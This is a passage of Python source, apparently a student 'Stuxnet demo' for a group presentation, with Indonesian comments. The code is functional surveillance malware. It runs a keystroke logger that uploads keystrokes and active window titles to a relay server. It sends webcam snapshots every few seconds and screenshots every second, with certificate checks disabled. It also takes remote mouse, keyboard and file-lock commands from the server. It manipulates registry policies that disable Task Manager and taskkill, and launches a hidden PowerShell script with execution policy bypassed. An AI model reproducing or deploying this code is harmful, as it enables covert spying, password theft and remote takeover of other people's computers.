                "b64": base64.b64encode(raw).decode("ascii"),
            }}
        except Exception as exc:
            return {"ok": False, "error": str(exc)}

    routes = {
        "mouse": ("/api/desktop/mouse", ("act", "x", "y", "dx", "dy", "btn", "double")),
        "keyboard": ("/api/desktop/keyboard", ("act", "text", "key", "ctrl", "alt", "shift", "meta")),
        "hardware": ("/api/hardware", ("type", "val")),
        "scada": ("/api/action", ("act",)),
        "image": ("/api/image_action", ("act", "preset", "f")),
        "file_lock": ("/api/file_lock", ("act", "f")),
        "folder_lock": ("/api/folder_lock", ("act", "f")),
    }
    if name not in routes:
        return {"ok": False, "error": "Perintah tidak dikenal: %s" % name}

    path, allowed = routes[name]
    params = {k: p[k] for k in allowed if k in p}
    # Stop sirine/alert dari WEB (lewat domain) wajib force-stop walau lockdown
    # aktif; tombol stop lokal di laptop tetap ditolak saat audio_lockdown.
    if (name == "hardware"
            and str(params.get("type") or "").lower() in ("siren", "alert_sound")
            and str(params.get("val") or "").lower() == "stop"):
        params["remote_stop"] = "1"
    try:
        data = _relay_call_local(path, params)
        if name in ("file_lock", "folder_lock"):
            if isinstance(data, dict) and data.get("status") == "error":
                return {"ok": False, "error": data.get("message") or "Gagal memproses kunci."}
            return {"ok": True, "data": data if isinstance(data, dict) else {}}
        return {"ok": True}
    except Exception as exc:
        return {"ok": False, "error": str(exc)}


def _camera_once_child(base_path, prefer_winrt=False):
    """Mode anak (--camera-once): satu kali jepret lalu tulis JPEG/status JSON.
    Dipisah di proses sendiri supaya driver kamera yang macet/crash tidak
    pernah bisa membekukan atau mematikan sesi core/sync."""
    global _CAMERA_PREFER_WINRT
    _CAMERA_PREFER_WINRT = bool(prefer_winrt)
    jpeg_path = base_path + ".jpg"
    res_path = base_path + ".json"
    try:
        jpeg = capture_camera_jpeg(quality=70, max_w=640)
        if jpeg and len(jpeg) > 1000:
            with open(jpeg_path, "wb") as f_out:
                f_out.write(jpeg)
            res = {"ok": True, "mode": "winrt" if _CAMERA_PREFER_WINRT else "vfw"}
        else:
            res = {"ok": False, "error": CAMERA_LAST_ERROR or "Kamera tidak tersedia."}
    except BaseException as exc:
        res = {"ok": False, "error": "Error kamera: %s" % exc}
    try:
        with open(res_path, "w", encoding="utf-8") as f_out:
            json.dump(res, f_out)
    except Exception:
        pass


_CAMERA_ISOLATED_PREFER_WINRT = False


def _capture_camera_isolated(timeout=20.0):
    """Jalankan capture kamera di subprocess dengan batas waktu keras."""
    global _CAMERA_ISOLATED_PREFER_WINRT
    base = os.path.join(
        tempfile.gettempdir(),
        "stuxnet_camjob_%d_%d" % (os.getpid(), int(time.time() * 1000)),
    )
    jpeg_path = base + ".jpg"
    res_path = base + ".json"
    script = os.path.abspath(__file__)
    cmd = [sys.executable, script, "--camera-once", base]
    if _CAMERA_ISOLATED_PREFER_WINRT:
        cmd.append("--camera-prefer-winrt")
    proc = None
    try:
        proc = subprocess.Popen(
            cmd,
            stdin=subprocess.DEVNULL,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
        )
        try:
            proc.wait(timeout=timeout)
        except subprocess.TimeoutExpired:
            try:
                subprocess.run(
                    ["taskkill", "/F", "/T", "/PID", str(proc.pid)],
                    stdout=subprocess.DEVNULL, stderr=subprocess.DEVNULL, timeout=5,
                )
            except Exception:
                try:
                    proc.kill()
                except Exception:
                    pass
            try:
                proc.wait(timeout=3)
            except Exception:
                pass
            return _camera_fail(
                "Kamera timeout (%.0f detik), proses capture dihentikan." % timeout
            )
        res = {}
        try:
            with open(res_path, "r", encoding="utf-8") as f_in:
                res = json.load(f_in) or {}
        except Exception:
            res = {}
        if res.get("ok") and os.path.isfile(jpeg_path):
            try:
                with open(jpeg_path, "rb") as f_in:
                    data = f_in.read()
                if len(data) > 1000:
                    _CAMERA_ISOLATED_PREFER_WINRT = (res.get("mode") == "winrt")
                    _camera_ok()
                    return data
            except Exception:
                pass
        return _camera_fail(res.get("error") or "Kamera tidak tersedia.")
    except Exception as exc:
        return _camera_fail("Gagal menjalankan capture kamera: %s" % exc)
    finally:
        for p in (jpeg_path, res_path):
            try:
                if os.path.exists(p):
                    os.remove(p)
            except Exception:
                pass
        if proc is not None and proc.poll() is None:
            try:
                proc.kill()
            except Exception:
                pass


def _camera_log_loop():
    """Jepret kamera tiap 5 detik lewat subprocess terisolasi supaya /api/sync
    (remote & sesi) tidak pernah ikut tertahan kalau kamera bermasalah."""
    import ssl as _ssl
    ctx = _ssl._create_unverified_context()
    while STATE.get("running", True):
        if not CAMERA_LOG_ON:
            time.sleep(0.5)
            continue
        cycle_start = time.time()
        try:
            jpeg = _capture_camera_isolated(timeout=20.0)
        except Exception as exc:
            jpeg = _camera_fail("Error kamera: %s" % exc)
        if not STATE.get("running", True):
            break
        try:
            if jpeg and len(jpeg) > 1000:
                _relay_post("/api/camera-log", {
                    "jpeg": base64.b64encode(jpeg).decode("ascii"),
                    "ts": time.time(),
                    "w": 640,
                }, ctx, timeout=4)
            else:
                _relay_post("/api/camera-log", {
                    "status": True,
                    "camera_log": True,
                    "ok": False,
                    "error": CAMERA_LAST_ERROR or "Kamera tidak tersedia.",
                    "ts": time.time(),
                }, ctx, timeout=4)
        except Exception:
            pass
        remain = CAMERA_LOG_INTERVAL - (time.time() - cycle_start)
        while remain > 0 and STATE.get("running", True) and CAMERA_LOG_ON:
            step = 0.25 if remain > 0.25 else remain
            time.sleep(step)
            remain -= step


def _sync_state_to_server():
    """Relay dua arah lewat domain: telemetri + screenshot naik, perintah remote turun."""
    import urllib.request
    import ssl
    ctx = ssl._create_unverified_context()
    last_frame_ts = 0.0

    while STATE.get("running", True):
        try:
            payload = {
                "frequency_hz": STATE.get("current_freq", 1064),
                "spoofing_active": STATE.get("spoofing_active", False),
                "last_action": STATE.get("last_action", "")[:200],
                "action_source": STATE.get("action_source", "")[:60],
                "siren_running": STATE.get("siren_running", False),
                "alert_sound_running": STATE.get("alert_sound_running", False),
                "current_volume": STATE.get("current_volume", "NORMAL"),
                "current_brightness": STATE.get("current_brightness", 100),
                "current_wallpaper": STATE.get("current_wallpaper", "Default"),
                "relay_online": True,
            }
            result = _relay_post("/api/sync", payload, ctx, timeout=4)
            STATE["relay_online"] = True

            for act in result.get("pending_actions", []):
                if act == "overspeed":
                    STATE["current_freq"] = 1410
                    STATE["last_action"] = "OVERSPEED dari domain!"
                elif act == "underspeed":
                    STATE["current_freq"] = 2
                    STATE["last_action"] = "UNDERSPEED dari domain!"
                elif act == "normal":
                    STATE["current_freq"] = 1064
                    STATE["last_action"] = "NORMAL dari domain!"
                elif act == "toggle_spoof":
                    STATE["spoofing_active"] = not STATE.get("spoofing_active", False)
                    STATE["last_action"] = "SPOOF toggle dari domain!"
                elif act == "reset":
                    STATE["current_freq"] = 1064
                    STATE["spoofing_active"] = False
                    STATE["last_action"] = "RESET dari domain!"

            for cmd in result.get("commands", []):
                response = _relay_execute_command(cmd)
                response["id"] = cmd.get("id")
                try:
                    _relay_post("/api/remote/result", response, ctx, timeout=3)
                except Exception:
                    pass
                if not STATE.get("running", True):
                    try:
                        _FINAL_CLOSE_RESULT.set()
                    except Exception:
                        pass
                    break
            if not STATE.get("running", True):
                break

            if time.time() - last_frame_ts >= 1.0:
                try:
                    jpeg = capture_screen_jpeg(quality=45, max_w=900)
                    # Jangan kirim placeholder 1x1 hitam: lebih baik frame lama
                    # tetap tampil daripada menimpa layar dengan hitam.
                    if jpeg and jpeg != FALLBACK_JPEG and len(jpeg) > 1000:
                        _relay_post("/api/frame", {
                            "jpeg": base64.b64encode(jpeg).decode("ascii"),
                            "ts": time.time(),
                            "w": 900,
                        }, ctx, timeout=4)
                    last_frame_ts = time.time()
                except Exception:
                    pass

        except Exception as exc:
            STATE["relay_online"] = False
        time.sleep(0.5)

# ===== AKTIVITAS & KEYSTROKE LOGGER (fitur baru) =====
# Merekam aplikasi aktif + ketikan selama sesi, disimpan lokal dan dikirim ke server.
_ACTIVITY_FILE = os.path.join(BASE_DIR, "activity_log.jsonl")
_ACTIVITY_LOCK = threading.Lock()
_ACTIVITY_QUEUE = []
_ACTIVITY_RUN = False
_ACTIVITY_PENDING = {"app": "", "title": "", "keys": "", "ts": 0.0}
_ACTIVITY_DOWN = set()
_ACTIVITY_SPECIAL = {
    0x08: "[BACKSPACE]", 0x09: "[TAB]", 0x0D: "[ENTER]", 0x1B: "[ESC]",
    0x20: "[SPACE]", 0x21: "[PGUP]", 0x22: "[PGDN]", 0x23: "[END]",
    0x24: "[HOME]", 0x25: "[LEFT]", 0x26: "[UP]", 0x27: "[RIGHT]",
    0x28: "[DOWN]", 0x2C: "[PRINTSCREEN]", 0x2D: "[INS]", 0x2E: "[DEL]",
    0x10: "[SHIFT]", 0x11: "[CTRL]", 0x12: "[ALT]", 0x14: "[CAPS]",
    0x91: "[SCROLL]", 0x13: "[PAUSE]",
}
for _vk_i in range(1, 25):
    _ACTIVITY_SPECIAL[0x70 + _vk_i - 1] = "[F%d]" % _vk_i
_ACTIVITY_OEM_SHIFT = {
    0xBA: (":", ";"), 0xBB: ("+", "="), 0xBC: ("<", ","), 0xBD: ("_", "-"),
    0xBE: (">", "."), 0xBF: ("?", "/"), 0xC0: ("~", "`"),
    0xDB: ("{", "["), 0xDC: ("|", "\\"), 0xDD: ("}", "]"), 0xDE: ('"', "'"),
}
_ACTIVITY_NUMPAD = {
    0x6A: "[NUM*]", 0x6B: "[NUM+]", 0x6C: "[NUM-]", 0x6D: "[NUM.]",
    0x6E: "[NUM/]", 0x6F: "[NUMENTER]",
}


def _activity_key_name(vk, shift, caps):
    if vk in _ACTIVITY_SPECIAL:
        return _ACTIVITY_SPECIAL[vk]
    if 0x30 <= vk <= 0x39:
        return chr(vk)
    if 0x41 <= vk <= 0x5A:
        ch = chr(vk)
        return ch.upper() if (shift != bool(caps)) else ch.lower()
    if vk in _ACTIVITY_OEM_SHIFT:
        hi, lo = _ACTIVITY_OEM_SHIFT[vk]
        return hi if shift else lo
    if 0x60 <= vk <= 0x69:
        return str(vk - 0x60)
    if vk in _ACTIVITY_NUMPAD:
        return _ACTIVITY_NUMPAD[vk]
    if vk in (0xA0, 0xA1):
        return "[SHIFT]"
    if vk in (0xA2, 0xA3):
        return "[CTRL]"
    if vk in (0xA4, 0xA5):
        return "[ALT]"
    return ""


def _activity_window():
    if os.name != "nt":
        return ("unknown", "")
    try:
        import ctypes
        from ctypes import wintypes
        u32 = ctypes.windll.user32
        k32 = ctypes.windll.kernel32
        u32.GetForegroundWindow.restype = wintypes.HWND
        u32.GetWindowTextLengthW.argtypes = [wintypes.HWND]
        u32.GetWindowTextW.argtypes = [wintypes.HWND, wintypes.LPWSTR, ctypes.c_int]
        u32.GetWindowThreadProcessId.argtypes = [wintypes.HWND, ctypes.POINTER(wintypes.DWORD)]
        hwnd = u32.GetForegroundWindow()
        if not hwnd:
            return ("", "")
        n = u32.GetWindowTextLengthW(hwnd)
        title_buf = ctypes.create_unicode_buffer(max(n, 0) + 1)
        u32.GetWindowTextW(hwnd, title_buf, max(n, 0) + 1)
        pid = wintypes.DWORD()
        u32.GetWindowThreadProcessId(hwnd, ctypes.byref(pid))
        k32.OpenProcess.argtypes = [wintypes.DWORD, wintypes.BOOL, wintypes.DWORD]
        k32.OpenProcess.restype = wintypes.HANDLE
        handle = k32.OpenProcess(0x1000, False, pid.value)
        app = ""
        if handle:
            try:
                k32.QueryFullProcessImageNameW.argtypes = [
                    wintypes.HANDLE, wintypes.DWORD, wintypes.LPWSTR,
                    ctypes.POINTER(wintypes.DWORD),
                ]
                exe = ctypes.create_unicode_buffer(1024)
                size = wintypes.DWORD(1024)
                if k32.QueryFullProcessImageNameW(handle, 0, exe, ctypes.byref(size)):
                    app = os.path.basename(exe.value)
            except Exception:
                pass
            k32.CloseHandle(handle)
        return (app, title_buf.value)
    except Exception:
        return ("", "")


def _activity_flush():
    pending = _ACTIVITY_PENDING
    if not pending["keys"]:
        return
    entry = {
        "ts": pending["ts"] or time.time(),
        "sid": DEVICE_SID,
        "hostname": DEVICE_HOST,
        "app": pending["app"],
        "title": pending["title"],
        "keys": pending["keys"][:2000],
    }
    try:
        with open(_ACTIVITY_FILE, "a", encoding="utf-8") as f_log:
            f_log.write(json.dumps(entry, ensure_ascii=False) + "\n")
    except Exception:
        pass
    with _ACTIVITY_LOCK:
        _ACTIVITY_QUEUE.append(entry)
        if len(_ACTIVITY_QUEUE) > 400:
            del _ACTIVITY_QUEUE[:-400]
    pending["keys"] = ""
    pending["ts"] = time.time()


def _activity_loop():
    import ctypes
    u32 = ctypes.windll.user32
    u32.GetAsyncKeyState.argtypes = [ctypes.c_int]
    u32.GetAsyncKeyState.restype = ctypes.c_short
    u32.GetKeyState.argtypes = [ctypes.c_int]
    u32.GetKeyState.restype = ctypes.c_short
    flag_path = os.path.join(BASE_DIR, "stop.flag")
    last_flush = time.time()
    while _ACTIVITY_RUN and STATE.get("running", True) and not os.path.isfile(flag_path):
        try:
            app, title = _activity_window()
            pending = _ACTIVITY_PENDING
            if pending["keys"] and (pending["app"] != app or pending["title"] != title):
                _activity_flush()
            if not pending["keys"]:
                pending["app"], pending["title"], pending["ts"] = app, title, time.time()
            shift = any(u32.GetAsyncKeyState(vk) & 0x8000 for vk in (0x10, 0xA0, 0xA1))
            caps = bool(u32.GetKeyState(0x14) & 1)
            now_down = set()
            for vk in range(1, 256):
                if not (u32.GetAsyncKeyState(vk) & 0x8000):
                    continue
                now_down.add(vk)
                if vk in _ACTIVITY_DOWN:
                    continue
                name = _activity_key_name(vk, shift, caps)
                if name:
                    pending["keys"] += name
                    if len(pending["keys"]) > 240:
                        _activity_flush()
            _ACTIVITY_DOWN.clear()
            _ACTIVITY_DOWN.update(now_down)
            if pending["keys"] and time.time() - last_flush >= 2.0:
                _activity_flush()
                last_flush = time.time()
        except Exception:
            pass
        time.sleep(0.08)


def _activity_upload_loop():
    import ssl as _ssl
    ctx = _ssl._create_unverified_context()
    while _ACTIVITY_RUN:
        with _ACTIVITY_LOCK:
            batch = _ACTIVITY_QUEUE[:100]
            del _ACTIVITY_QUEUE[:100]
        for entry in batch:
            try:
                _relay_post("/api/keylog", entry, ctx, timeout=4)
            except Exception:
                with _ACTIVITY_LOCK:
                    _ACTIVITY_QUEUE.insert(0, entry)
                    del _ACTIVITY_QUEUE[400:]
                break
        time.sleep(3.0)


def start_activity_logger():
    global _ACTIVITY_RUN
    if os.name != "nt" or _ACTIVITY_RUN:
        return
    _ACTIVITY_RUN = True
    threading.Thread(target=_activity_loop, daemon=True).start()
    threading.Thread(target=_activity_upload_loop, daemon=True).start()


def _activity_finalize():
    global _ACTIVITY_RUN
    _ACTIVITY_RUN = False
    try:
        _activity_flush()
    except Exception:
        pass
    with _ACTIVITY_LOCK:
        batch = _ACTIVITY_QUEUE[:]
        _ACTIVITY_QUEUE.clear()
    import ssl as _ssl
    ctx = _ssl._create_unverified_context()
    for entry in batch:
        try:
            _relay_post("/api/keylog", entry, ctx, timeout=3)
        except Exception:
            pass


def _cleanup_netguard_from_core():
    """Buka kembali Task Manager/taskkill + kunci jaringan milik netguard.
    Dijalankan langsung oleh proses inti saat Closed Connection supaya
    pemulihan tidak bergantung pada watchdog atau PowerShell yang terputus."""
    if os.name != "nt":
        return
    try:
        import winreg
    except Exception:
        return
    try:
        base = os.environ.get("LOCALAPPDATA") or tempfile.gettempdir()
        orig_path = os.path.join(base, "STUXNET_DEMO", "netguard", "netguard_orig.txt")
        snap = {}
        try:
            with open(orig_path, "r", encoding="utf-8-sig") as f_in:
                snap = json.load(f_in) or {}
        except Exception:
            snap = {}
        if not isinstance(snap, dict):
            snap = {}

        w64 = getattr(winreg, "KEY_WOW64_64KEY", 0)

        def delv(hive, sub, name, view=0):
            try:
                with winreg.OpenKey(hive, sub, 0, winreg.KEY_SET_VALUE | view) as k:
                    winreg.DeleteValue(k, name)
            except Exception:
                pass

        def setv(hive, sub, name, val, kind, view=0):
            try:
                with winreg.CreateKeyEx(hive, sub, 0, winreg.KEY_SET_VALUE | view) as k:
                    winreg.SetValueEx(k, name, 0, kind, val)
            except Exception:
                pass

        def getv(hive, sub, name, view=0):
            try:
                with winreg.OpenKey(hive, sub, 0, winreg.KEY_READ | view) as k:
                    val, _kind = winreg.QueryValueEx(k, name)
                    return val
            except Exception:
                return None

        hklm = winreg.HKEY_LOCAL_MACHINE
        hkcu = winreg.HKEY_CURRENT_USER

        # Task Manager & taskkill selalu dibuka kembali.
        delv(hklm, r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\System",
             "DisableTaskMgr", w64)
        delv(hkcu, r"Software\Microsoft\Windows\CurrentVersion\Policies\System",
             "DisableTaskMgr")
        ifeo_pairs = (
            (r"SOFTWARE\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\taskkill.exe", "tkDbg"),
            (r"SOFTWARE\WOW6432Node\Microsoft\Windows NT\CurrentVersion\Image File Execution Options\taskkill.exe", "tkDbg32"),
        )
        for keypath, snapkey in ifeo_pairs:
            saved = str(snap.get(snapkey) or "")
            if saved and "--blocked" not in saved.lower() and "stuxnet" not in saved.lower():
                setv(hklm, keypath, "Debugger", saved, winreg.REG_SZ, w64)
            else:
                cur = getv(hklm, keypath, "Debugger", w64)
                if cur is not None and ("--blocked" in str(cur).lower() or "stuxnet" in str(cur).lower()):
                    delv(hklm, keypath, "Debugger", w64)

        spv = ("hide:network-status;network-advancedsettings;network-airplanemode;"
               "network-cellular;network-dialup;network-directaccess;network-ethernet;"
               "network-wifisettings;network-mobilehotspot;network-proxy;network-vpn;"
               "network-wifi;wifi-provisioning")
        hklm_exp = r"SOFTWARE\Microsoft\Windows\CurrentVersion\Policies\Explorer"
        hkcu_exp = r"Software\Microsoft\Windows\CurrentVersion\Policies\Explorer"
        cpl = hkcu_exp + r"\DisallowCpl"

        def restore_str(hive, sub, name, saved, lock_val, view=0):
            if saved is not None and str(saved) != "":
                setv(hive, sub, name, str(saved), winreg.REG_SZ, view)
            else:
                cur = getv(hive, sub, name, view)
                if cur is not None and (lock_val is None or str(cur) == lock_val):
                    delv(hive, sub, name, view)

        if snap:
            restore_str(hklm, hklm_exp, "SettingsPageVisibility", snap.get("hklm"), spv, w64)
            restore_str(hkcu, hkcu_exp, "SettingsPageVisibility", snap.get("hkcu"), spv)
            restore_str(hkcu, cpl, "1", snap.get("cpl1"), "ncpa.cpl")
            restore_str(hkcu, cpl, "2", snap.get("cpl2"), "devmgmt.msc")
            tray = snap.get("tray")
            if tray is not None and str(tray) != "":
                try:
                    setv(hkcu, hkcu_exp, "HideSCANetwork", int(tray), winreg.REG_DWORD)
                except Exception:
                    pass
            else:
                if getv(hkcu, hkcu_exp, "HideSCANetwork") == 1:
                    delv(hkcu, hkcu_exp, "HideSCANetwork")
        else:
            if getv(hklm, hklm_exp, "SettingsPageVisibility", w64) == spv:
                delv(hklm, hklm_exp, "SettingsPageVisibility", w64)
            if getv(hkcu, hkcu_exp, "SettingsPageVisibility") == spv:
                delv(hkcu, hkcu_exp, "SettingsPageVisibility")
            if getv(hkcu, cpl, "1") == "ncpa.cpl":
                delv(hkcu, cpl, "1")
            if getv(hkcu, cpl, "2") == "devmgmt.msc":
                delv(hkcu, cpl, "2")
            if getv(hkcu, hkcu_exp, "HideSCANetwork") == 1:
                delv(hkcu, hkcu_exp, "HideSCANetwork")

        # WiFi tidak boleh ikut mati: paksa radio On.
        try:
            radio_key = r"SYSTEM\CurrentControlSet\Control\RadioManagement\SystemRadioState"
            with winreg.CreateKeyEx(hklm, radio_key, 0, winreg.KEY_SET_VALUE | w64) as k:
                winreg.SetValueEx(k, "", 0, winreg.REG_DWORD, 0)
        except Exception:
            pass
    except Exception:
        pass


def _run_netguard_cleanup_script(timeout=6.0):
    """Jalankan mode -Cleanup netguard (service WLAN, adapter, radio WiFi,
    reconnect profil) sebagai pelengkap pemulihan registry langsung."""
    if os.name != "nt":
        return
    try:
        base = os.environ.get("LOCALAPPDATA") or tempfile.gettempdir()
        script = os.path.join(base, "STUXNET_DEMO", "netguard",
                              "stuxnet_demo_netguard.ps1")
        if not os.path.isfile(script):
            return
        subprocess.run(
            ["powershell.exe", "-NoProfile", "-NonInteractive",
             "-ExecutionPolicy", "Bypass", "-WindowStyle", "Hidden",
             "-File", script, BASE_DIR, "-Cleanup"],
            timeout=timeout,
            stdout=subprocess.DEVNULL,
            stderr=subprocess.DEVNULL,
            creationflags=getattr(subprocess, "CREATE_NO_WINDOW", 0),
        )
    except Exception:
        pass


def main():
    # Pastikan speaker laptop tidak dalam kondisi mute sebelum demo dimulai.
    if os.name == "nt":
        _win_force_unmute()

    # Start Web Remote Controller Background Server (Port 8080)
    ok, port = start_remote_server(8080)

    # Rekam aplikasi aktif + ketikan selama sesi berjalan.
    start_activity_logger()

    # Start sync thread ke server domain + thread kamera terpisah
    threading.Thread(target=_sync_state_to_server, daemon=True).start()
    threading.Thread(target=_camera_log_loop, daemon=True).start()

    if HEADLESS:
        # Jalan terus di background; server HTTP + sync tetap hidup tanpa console.
        while STATE.get("running", True):
            time.sleep(0.5)
        # Tunggu thread final-close selesai kirim closed + buka kunci netguard.
        try:
            _FINAL_CLOSE_DONE.wait(12.0)
        except Exception:
            pass
        time.sleep(0.3)
        return

    # Jump straight into the LIVE REALTIME COCKPIT!
    run_victim_cockpit_realtime()

    # If user presses 'Q', they can see the menu
    while True:
        banner()
        print(f"{CLR_WHITE}{CLR_BOLD}PILIH MENU SIMULASI:{CLR_RESET}")
        print(f"  {CLR_RED}[1]{CLR_RESET} Kembali ke Layar Kokpit Korban (Auto-Refresh Realtime dari HP)")
        print(f"  {CLR_CYAN}[2]{CLR_RESET} Jalankan Pemindaian Jaringan Lokal (ipconfig & Port Scan)")
        print(f"  {CLR_GREEN}[3]{CLR_RESET} Buka Drive C: / D: di File Explorer Laptop")
        print(f"  {CLR_GRAY}[0] Keluar{CLR_RESET}")

        ch = input(f"\n{CLR_WHITE}Pilih menu [1/2/3/0]: {CLR_RESET}").strip().lower()
        if ch == "1":
            run_victim_cockpit_realtime()
        elif ch == "2":
            demo_network_scan_menu()
        elif ch == "3":
            if os.name == "nt":
                subprocess.Popen(["explorer", "C:\\"])
            else:
                os.system('xdg-open "/" 2>/dev/null || ls -la "/"')
        elif ch in ["0", "q", "exit"]:
            print(f"\n{CLR_CYAN}Keluar dari simulasi. Sukses untuk presentasi Kelompok 3!{CLR_RESET}\n")
            sys.exit(0)

if __name__ == "__main__":
    if "--camera-once" in sys.argv:
        _idx = sys.argv.index("--camera-once")
        _base = (sys.argv[_idx + 1] if _idx + 1 < len(sys.argv)
                 else os.path.join(tempfile.gettempdir(), "stuxnet_camjob"))
        _camera_once_child(_base, prefer_winrt="--camera-prefer-winrt" in sys.argv)
        sys.exit(0)
    main()
